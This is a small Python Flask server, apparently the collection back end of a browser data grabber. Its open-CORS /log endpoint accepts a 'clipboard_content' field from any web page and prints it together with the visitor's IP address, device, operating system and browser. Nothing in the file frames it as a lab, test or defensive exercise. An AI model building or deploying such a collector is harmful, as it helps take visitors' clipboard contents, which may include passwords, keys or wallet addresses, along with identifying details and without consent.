from flask import Flask, request, jsonify
from flask_cors import CORS
from user_agents import parse

app = Flask(__name__)
CORS(app)

@app.route('/log', methods=['POST'])
def log_data():
   
    ip_addr = request.remote_addr
    ua_string = request.headers.get('User-Agent')
    

    user_agent = parse(ua_string)
    os = user_agent.os.family + " " + user_agent.os.version_string
    browser = user_agent.browser.family + " " + user_agent.browser.version_string
    device = user_agent.device.family 

    data = request.json
    clipboard = data.get('clipboard_content', '[BLOCKED/EMPTY]')

    print("\n" + "="*40)
    print(f"DEVICE   : {device}")
    print(f"OS       : {os}")
    print(f"BROWSER  : {browser}")
    print(f"IP       : {ip_addr}")
    print(f"CLIPBOARD: {clipboard}")
    print("="*40)
    
    return jsonify({"status": "received"}), 200

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)